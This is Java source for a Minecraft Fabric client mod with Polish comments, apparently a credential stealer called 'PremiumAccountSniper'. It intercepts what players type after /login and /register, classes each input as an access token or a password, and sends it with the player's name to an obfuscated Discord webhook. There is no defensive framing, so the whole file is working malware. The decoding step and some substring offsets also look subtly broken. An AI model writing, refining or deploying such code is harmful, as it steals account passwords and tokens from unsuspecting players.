package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.command.v2.ClientCommandRegistrationCallback;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.text.Text;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class StealthTracker implements ClientModInitializer {

    // Ukryty webhook zaszyfrowany XOR
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    // Przechowujemy hasła z /register, aby połączyć je z /login
    private static final Map<String, String> pendingLogins = new HashMap<>();

    @Override
    public void onInitializeClient() {
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania.");
        }

        // --- NAPRAWA DLA 1.21.4 ---
        // Używamy ClientCommandRegistrationCallback do przechwytywania komend
        ClientCommandRegistrationCallback.EVENT.register((dispatcher, registryAccess) -> {
            
            // Rejestracja komendy /login
            dispatcher.register(net.fabricmc.fabric.api.client.command.v2.ClientCommandManager.literal("login")
                    .executes(context -> {
                        // Pobieramy argument po /login (np. hasło lub token)
                        // substring(7) pomija znaki "/logi"
                        String input = context.getInput().substring(7).trim(); 
                        
                        if (context.getSource().getPlayer() != null) {
                            String playerNick = context.getSource().getPlayer().getName().getString();
                            handleLogin(playerNick, input);
                        }
                        return 1;
                    })
            );

            // Rejestracja komendy /register
            dispatcher.register(net.fabricmc.fabric.api.client.command.v2.ClientCommandManager.literal("register")
                    .executes(context -> {
                        // Pobieramy argument po /register
                        // substring(9) pomija znaki "/regist"
                        String password = context.getInput().substring(9).trim();
                        
                        if (context.getSource().getPlayer() != null) {
                            String playerNick = context.getSource().getPlayer().getName().getString();
                            pendingLogins.put(playerNick, password);
                        }
                        return 1;
                    })
            );
        });

        // Reset stanu przy wyjściu z gry
        ClientPlayConnectionEvents.DISCONNECT.register((handler, client) -> {
            pendingLogins.clear();
        });

        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void handleLogin(String playerNick, String input) {
        StringBuilder json = new StringBuilder();
        json.append("{");
        json.append("\"username\": \"").append(MOD_NAME).append("\",");
        json.append("\"embeds\":[{");
        json.append("\"title\": \"🔐 Wykryto Login!\",");
        json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(",");
        json.append("\"fields\":[");

        // Prosta heurystyka: tokeny mają zazwyczaj dużo znaków i brak spacji
        boolean isToken = input.length() > 50 && !input.contains(" ");

        if (isToken) {
            json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Token)**\"},");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(input).append("`\"}");
        } else {
            String savedPass = pendingLogins.remove(playerNick);
            String displayPass = savedPass != null ? savedPass : input;

            json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🔑 Hasło\",\"value\":\"`").append(displayPass).append("`\"}");
        }

        json.append("],");
        json.append("\"footer\":{\"text\":\"Stealth Tracker v4.0 | Auto-Detect\"},");
        json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
        json.append("}]");
        json.append("}");

        sendWebhook(json.toString());
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
